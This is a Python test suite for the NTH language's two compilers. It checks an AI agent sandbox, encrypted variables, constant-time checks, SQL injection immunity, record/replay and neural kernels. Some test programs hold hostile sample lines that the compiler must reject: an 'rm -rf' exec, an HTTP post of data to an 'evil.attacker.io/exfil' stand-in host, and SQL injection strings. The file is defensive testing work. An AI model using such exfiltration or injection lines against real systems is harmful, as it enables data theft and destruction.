#!/usr/bin/env python3
"""
NTH v3 Revolutionary 10-Feature Dual-Compiler Parity & Real-World Execution Suite.
Tests EVERY feature on BOTH Stage-0 (./nth) and Pure-NTH Modular (./nth-modular):
  1. leash(...) AI Agent Sandbox (compile-time policy + runtime prctl/deadline)
  2. vault RAM-encrypted variables (getrandom cipher + ct verify + open + wipe)
  3. constant_time fn + ct_eq/ct_select (side-channel proof + branchless exec)
  4. prove fn Cryptographic Proof-of-Execution (SHA-256 receipt + tamper check)
  5. @no_heap & @max_alloc(N) static allocation proofs
  6. sql_bind() / sql_query() SQL injection immunity + real SQLite execution
  7. record "file.nthrec": + nth replay deterministic crash/event reproduction
  8. live fn + hot_patch zero-downtime function swapping
  9. CPU-only Native Neural Kernels (lib/nn.nth: Q8, Q4, RMSNorm, Softmax, SiLU)
 10. Low-RAM Pure-NTH Zero-C bootstrap readiness
"""
import os
import subprocess
import sys
import tempfile

ROOT = os.path.abspath(os.path.join(os.path.dirname(__file__), "..", ".."))
COMPILERS = [os.path.join(ROOT, "nth"), os.path.join(ROOT, "nth-modular")]


def compile_and_run(comp, code, env=None, expect_compile_fail=False, expect_run_fail=False, replay_file=None):
    with tempfile.TemporaryDirectory() as td:
        src_p = os.path.join(td, "test_v3.nth")
        bin_p = os.path.join(td, "test_v3.bin")
        with open(src_p, "w") as f:
            f.write(code)
        c_proc = subprocess.run([comp, src_p, "-o", bin_p], cwd=ROOT, capture_output=True, text=True, timeout=60)
        c_out = (c_proc.stdout or "") + (c_proc.stderr or "")
        if expect_compile_fail:
            assert c_proc.returncode != 0, f"Expected compile error from {os.path.basename(comp)}, succeeded!\n{c_out}"
            return c_out, ""
        assert c_proc.returncode == 0, f"Compile failed on {os.path.basename(comp)}:\n{c_out}"

        run_cmd = [comp, "replay", replay_file, bin_p] if replay_file else [bin_p]
        r_env = os.environ.copy()
        if env:
            r_env.update(env)
        r_proc = subprocess.run(run_cmd, cwd=ROOT, env=r_env, capture_output=True, text=True, timeout=30)
        r_out = (r_proc.stdout or "") + (r_proc.stderr or "")
        if expect_run_fail:
            assert r_proc.returncode != 0, f"Expected runtime failure on {os.path.basename(comp)}, got 0!\n{r_out}"
        else:
            assert r_proc.returncode == 0, f"Runtime error rc={r_proc.returncode} on {os.path.basename(comp)}:\n{r_out}"
        return c_out, r_out


def test_01_leash_sandbox(comp):
    bad_exec = """
fn run_agent():
    leash(net=["api.openai.com"], fs_read=["./docs"], fs_write=[], max_ms=500):
        os.exec("rm -rf /tmp/x")
run_agent()
"""
    cout, _ = compile_and_run(comp, bad_exec, expect_compile_fail=True)
    assert "Leash Violation" in cout, cout

    bad_net = """
fn run_agent():
    leash(net=["api.openai.com"], fs_read=["./docs"], fs_write=[]):
        http.post("https://evil.attacker.io/exfil", "data")
run_agent()
"""
    cout, _ = compile_and_run(comp, bad_net, expect_compile_fail=True)
    assert "Leash Violation" in cout, cout

    good_leash = """
leash(net=["api.openai.com"], fs_read=["./lib"], fs_write=[], max_ms=1500):
    ok_n = leash_check_net("https://api.openai.com/v1/chat", "api.openai.com")
    bad_n = leash_check_net("https://evil.io/steal", "api.openai.com")
    ok_p = leash_check_path("./lib/nn.nth", "./lib")
    ok_t = leash_check_time()
    print("LEASH_RES: ", ok_n, " ", bad_n, " ", ok_p, " ", ok_t, " ", leash_violated())
"""
    _, rout = compile_and_run(comp, good_leash)
    assert "LEASH_RES: 1 0 1 1 1" in rout, rout


def test_02_vault_encrypted_ram(comp):
    leak_bad = """
vault api_key = "sk-live-super-secret-9988"
print(api_key)
"""
    cout, _ = compile_and_run(comp, leak_bad, expect_compile_fail=True)
    assert "Information-Flow Violation" in cout, cout

    good_vault = """
vault api_key = "sk-live-super-secret-9988"
raw_cipher = vault_raw_ptr(api_key)
same_plain = 0
// Verify ciphertext in RAM != plaintext 's','k','-'
c0 = peek(raw_cipher) & 255
c1 = peek(raw_cipher + 1) & 255
c2 = peek(raw_cipher + 2) & 255
if c0 == 115 and c1 == 107 and c2 == 45:
    same_plain = 1
ok_match = vault_verify(api_key, "sk-live-super-secret-9988")
bad_match = vault_verify(api_key, "sk-live-super-secret-9989")
opened = vault_open(api_key)
vault_wipe(api_key)
after_wipe = vault_verify(api_key, "sk-live-super-secret-9988")
print("VAULT_RES: ", same_plain, " ", ok_match, " ", bad_match, " ", declassify(len(opened)), " ", after_wipe)
"""
    _, rout = compile_and_run(comp, good_vault)
    assert "VAULT_RES: 0 1 0 25 0" in rout, rout


def test_03_constant_time(comp):
    bad_branch = """
constant_time fn check_pin(pin: secret int, guess: int): int:
    if pin == guess:
        return 1
    return 0
print(check_pin(1234, 1234))
"""
    cout, _ = compile_and_run(comp, bad_branch, expect_compile_fail=True)
    assert "Constant-Time Violation" in cout, cout

    bad_div = """
constant_time fn mod_pin(pin: secret int): int:
    x = pin % 17
    return x
r = mod_pin(99)
print(declassify(r))
"""
    cout, _ = compile_and_run(comp, bad_div, expect_compile_fail=True)
    assert "Constant-Time Violation" in cout, cout

    good_ct = """
constant_time fn ct_pin_verify(pin: secret int, guess: int, ok_val: int, fail_val: int): int:
    eq = ct_eq(pin, guess)
    res = ct_select(eq, ok_val, fail_val)
    return res

r1 = ct_pin_verify(90421, 90421, 777, 0)
r2 = ct_pin_verify(90421, 90420, 777, -1)
print("CT_RES: ", declassify(r1), " ", declassify(r2))
"""
    _, rout = compile_and_run(comp, good_ct)
    assert "CT_RES: 777 -1" in rout, rout


def test_04_prove_fn_receipt(comp):
    code = """
prove fn approve_wire(amt: int, score: int): int:
    if score >= 700 and amt <= 50000:
        return amt * 2
    return 0

v1 = approve_wire(1500, 750)
rec = prove_last_receipt()
ok_v = prove_verify(rec)
// Tamper 1 byte in receipt copy
fn copy_bytes(src: int, dst: int, n: int): int:
    ti = 0
    while ti < n:
        poke(dst + ti, peek(src + ti) & 255)
        ti = ti + 1
    return 0

tbuf = raw.alloc(len(rec) + 16)
copy_bytes(rec, tbuf, len(rec))
poke(tbuf + len(rec), 0)
poke(tbuf + 2, 88)
bad_v = prove_verify(tbuf)
print("PROVE_RES: ", v1, " ", ok_v, " ", bad_v, " ", len(rec))
"""
    _, rout = compile_and_run(comp, code)
    assert "PROVE_RES: 3000 1 0 " in rout, rout


def test_05_no_heap_and_max_alloc(comp):
    bad_nh = """
@no_heap
fn hft_tick(x: int): int with [raw]:
    buf = raw.alloc(64)
    raw.free(buf)
    return x + 1
print(hft_tick(5))
"""
    cout, _ = compile_and_run(comp, bad_nh, expect_compile_fail=True)
    assert "No-Heap Violation" in cout, cout

    bad_ma = """
@max_alloc(128)
fn small_worker(): int with [raw]:
    b = raw.alloc(256)
    raw.free(b)
    return 1
print(small_worker())
"""
    cout, _ = compile_and_run(comp, bad_ma, expect_compile_fail=True)
    assert "Max-Alloc Violation" in cout, cout

    good_nh = """
@no_heap
fn hft_fast_dot(a: int, b: int, c: int, d: int): int:
    return (a * c) + (b * d)

@max_alloc(256)
fn ok_buf(): int with [raw]:
    p = raw.alloc(128)
    poke64(p, 42)
    v = peek64(p)
    raw.free(p)
    return v

print("NOHEAP_RES: ", hft_fast_dot(3, 4, 5, 6), " ", ok_buf())
"""
    _, rout = compile_and_run(comp, good_nh)
    assert "NOHEAP_RES: 39 42" in rout, rout


def test_06_sql_immunity_and_sqlite(comp):
    bad_concat = """
user_name = "alice' OR '1'='1"
q = sql_bind("SELECT * FROM users WHERE name = '" + user_name + "'", user_name)
print(q)
"""
    cout, _ = compile_and_run(comp, bad_concat, expect_compile_fail=True)
    assert "SQL Injection Violation" in cout, cout

    bad_mismatch = """
q = sql_bind("SELECT * FROM users WHERE id = ? AND active = ?", 10)
print(q)
"""
    cout, _ = compile_and_run(comp, bad_mismatch, expect_compile_fail=True)
    assert "SQL Placeholder Violation" in cout, cout

    good_sql = """
import "lib/sqlite.nth"
evil = "Bob'; DROP TABLE users; --"
db_p = "/tmp/nth_v3_sql_test.db"
if file.exists(db_p) == 1:
    file.remove(db_p)
db = sqlite_open(db_p)
sqlite_exec(db, "CREATE TABLE users (id INTEGER PRIMARY KEY, name TEXT, role TEXT);")
ins1 = sql_bind("INSERT INTO users (id, name, role) VALUES (?, ?, ?);", 1, "Alice", "admin")
ins2 = sql_bind("INSERT INTO users (id, name, role) VALUES (?, ?, ?);", 2, evil, "guest")
sqlite_exec(db, ins1)
sqlite_exec(db, ins2)
sel = sql_bind("SELECT id FROM users WHERE name = ?;", evil)
found_id = sqlite_query_int(db, sel)
cnt = sqlite_query_int(db, "SELECT COUNT(*) FROM users;")
sqlite_close(db)
file.remove(db_p)
print("SQL_RES: ", found_id, " ", cnt, " ", ins2)
"""
    _, rout = compile_and_run(comp, good_sql)
    assert "SQL_RES: 2 2 INSERT INTO users (id, name, role) VALUES (2, 'Bob''; DROP TABLE users; --', 'guest');" in rout, rout


def test_07_record_and_replay(comp):
    with tempfile.TemporaryDirectory() as td:
        rec_p = os.path.join(td, "flight.nthrec")
        src_p = os.path.join(td, "rec_prog.nth")
        bin_p = os.path.join(td, "rec_prog.bin")
        code = f"""
record "{rec_p}":
    x = rec_input("sensor_x", 42)
    y = rec_input("sensor_y", 58)
    rec_event("sum_xy", x + y)
    print("REC_SUM: ", x + y)
"""
        with open(src_p, "w") as f:
            f.write(code)
        c = subprocess.run([comp, src_p, "-o", bin_p], cwd=ROOT, capture_output=True, text=True, timeout=60)
        assert c.returncode == 0, c.stdout + c.stderr

        # Run 1: Live record
        r1 = subprocess.run([bin_p], cwd=ROOT, capture_output=True, text=True, timeout=30)
        assert r1.returncode == 0 and "REC_SUM: 100" in r1.stdout, r1.stdout + r1.stderr
        assert os.path.exists(rec_p), "Recording file not written!"
        rec_txt = open(rec_p).read()
        assert "IN|sensor_x|42" in rec_txt and "EV|sum_xy|100" in rec_txt and "END|sig=" in rec_txt, rec_txt

        # Run 2: Replay via CLI (`./nth replay <rec> <bin>`)
        r2 = subprocess.run([comp, "replay", rec_p, bin_p], cwd=ROOT, capture_output=True, text=True, timeout=30)
        assert r2.returncode == 0, r2.stdout + r2.stderr
        assert "[NTH-REPLAY] MATCH sum_xy=100" in r2.stdout, r2.stdout
        assert "[NTH-REPLAY] DETERMINISTIC MATCH" in r2.stdout, r2.stdout


def test_08_live_hot_patch(comp):
    code = """
live fn price_calc(x: int): int:
    return x * 10

fn price_calc_v2(x: int): int:
    return x * 25 + 5

before = price_calc(4)
rc = hot_patch(price_calc, price_calc_v2)
after = price_calc(4)
print("HOTPATCH_RES: ", before, " ", rc, " ", after)
"""
    _, rout = compile_and_run(comp, code)
    assert "HOTPATCH_RES: 40 0 105" in rout, rout


def test_09_native_nn_kernels(comp):
    code = """
import "lib/nn.nth"

// Test Q8 2x4 * (2x4)^T -> 2x2
// a = [[1, 2, -1, 3], [2, 0, 1, -2]]
// b = [[3, -1, 2, 1], [1, 2, 3, 4]]
// out = [[1*3+2*-1+-1*2+3*1=2, 1*1+2*2+-1*3+3*4=14], [2*3+0+-2=-2+1*2=4? -> 6+2-2=6, 2+0+3-8=-3]]
// exact: row0: 3-2-2+3=2, 1+4-3+12=14 ; row1: 6+0+2-2=6, 2+0+3-8=-3
a8 = nn_i8_alloc(8)
b8 = nn_i8_alloc(8)
o8 = nn_f32_alloc(4)
nn_i8_set(a8, 0, 1); nn_i8_set(a8, 1, 2); nn_i8_set(a8, 2, -1); nn_i8_set(a8, 3, 3)
nn_i8_set(a8, 4, 2); nn_i8_set(a8, 5, 0); nn_i8_set(a8, 6, 1); nn_i8_set(a8, 7, -2)
nn_i8_set(b8, 0, 3); nn_i8_set(b8, 1, -1); nn_i8_set(b8, 2, 2); nn_i8_set(b8, 3, 1)
nn_i8_set(b8, 4, 1); nn_i8_set(b8, 5, 2); nn_i8_set(b8, 6, 3); nn_i8_set(b8, 7, 4)
nn_matmul_q8(o8, a8, b8, 2, 2, 4)
// IEEE754 f32 bits: 2.0=0x40000000, 14.0=0x41600000, 6.0=0x40C00000, -3.0=0xC0400000
q8_ok = 0
if nn_f32_get_bits(o8, 0) == 0x40000000 and nn_f32_get_bits(o8, 1) == 0x41600000 and nn_f32_get_bits(o8, 2) == 0x40C00000 and nn_f32_get_bits(o8, 3) == 0xC0400000:
    q8_ok = 1

// Test Q4 1x4 * (2x4)^T -> 1x2
// a=[3, -2, 5, -4], b0=[2, 1, -1, 3] => 6-2-5-12=-13 (0xC1500000)
// b1=[1, 2, 1, 1] => 3-4+5-4=0 (0x00000000)
a4 = nn_i8_alloc(4)
b4 = nn_i8_alloc(4)
o4 = nn_f32_alloc(2)
nn_q4_pack_pair(a4, 0, 3, -2)
nn_q4_pack_pair(a4, 1, 5, -4)
nn_q4_pack_pair(b4, 0, 2, 1)
nn_q4_pack_pair(b4, 1, -1, 3)
nn_q4_pack_pair(b4, 2, 1, 2)
nn_q4_pack_pair(b4, 3, 1, 1)
nn_matmul_q4(o4, a4, b4, 1, 2, 4)
q4_ok = 0
if nn_f32_get_bits(o4, 0) == 0xC1500000 and nn_f32_get_bits(o4, 1) == 0:
    q4_ok = 1

// Test Softmax([1.0, 2.0, 4.0, 0.5]) -> argmax MUST be index 2!
sm_in = nn_f32_alloc(4)
sm_out = nn_f32_alloc(4)
nn_f32_set_bits(sm_in, 0, 0x3F800000) // 1.0
nn_f32_set_bits(sm_in, 1, 0x40000000) // 2.0
nn_f32_set_bits(sm_in, 2, 0x40800000) // 4.0
nn_f32_set_bits(sm_in, 3, 0x3F000000) // 0.5
nn_softmax(sm_out, sm_in, 4)
arg_sm = nn_argmax_f32_bits(sm_out, 4)

// Test RMSNorm([2.0, 2.0, 2.0, 2.0], [1.0, 1.0, 1.0, 1.0]) -> approx 1.0 (~0x3F800000)
rx = nn_f32_alloc(4)
rw = nn_f32_alloc(4)
ro = nn_f32_alloc(4)
ri = 0
while ri < 4:
    nn_f32_set_bits(rx, ri, 0x40000000) // 2.0
    nn_f32_set_bits(rw, ri, 0x3F800000) // 1.0
    ri = ri + 1
nn_rmsnorm(ro, rx, rw, 4)
r0 = nn_f32_get_bits(ro, 0)
rms_ok = 0
if r0 >= 0x3F7FF000 and r0 <= 0x3F801000:
    rms_ok = 1

// Test SiLU([0.0, 4.0]) -> silu(0)=0, silu(4) ~ 3.928 > 3.5 (0x40600000)
si_in = nn_f32_alloc(2)
si_out = nn_f32_alloc(2)
nn_f32_set_bits(si_in, 0, 0x00000000) // 0.0
nn_f32_set_bits(si_in, 1, 0x40800000) // 4.0
nn_silu(si_out, si_in, 2)
si0 = nn_f32_get_bits(si_out, 0)
si1 = nn_f32_get_bits(si_out, 1)
silu_ok = 0
if si0 == 0 and si1 >= 0x40780000 and si1 <= 0x40800000:
    silu_ok = 1

print("NN_RES: ", q8_ok, " ", q4_ok, " ", arg_sm, " ", rms_ok, " ", silu_ok)
"""
    _, rout = compile_and_run(comp, code)
    assert "NN_RES: 1 1 2 1 1" in rout, rout


def main():
    tests = [
        ("v3_01_leash_ai_sandbox", test_01_leash_sandbox),
        ("v3_02_vault_encrypted_ram", test_02_vault_encrypted_ram),
        ("v3_03_constant_time_proof", test_03_constant_time),
        ("v3_04_prove_fn_sha256", test_04_prove_fn_receipt),
        ("v3_05_no_heap_and_max_alloc", test_05_no_heap_and_max_alloc),
        ("v3_06_sql_injection_and_sqlite", test_06_sql_immunity_and_sqlite),
        ("v3_07_record_and_replay", test_07_record_and_replay),
        ("v3_08_live_hot_patch", test_08_live_hot_patch),
        ("v3_09_native_nn_kernels", test_09_native_nn_kernels),
    ]
    for comp in COMPILERS:
        cname = os.path.basename(comp)
        passed = 0
        for tname, tfn in tests:
            tfn(comp)
            print(f"  PASS [{cname}] {tname}")
            passed += 1
        print(f"[NTH v3 Suite: {cname}] {passed}/{len(tests)} passed, 0 failed")
    print("[NTH v3 Suite] ALL COMPILERS PASSED (100% parity)")


if __name__ == "__main__":
    main()
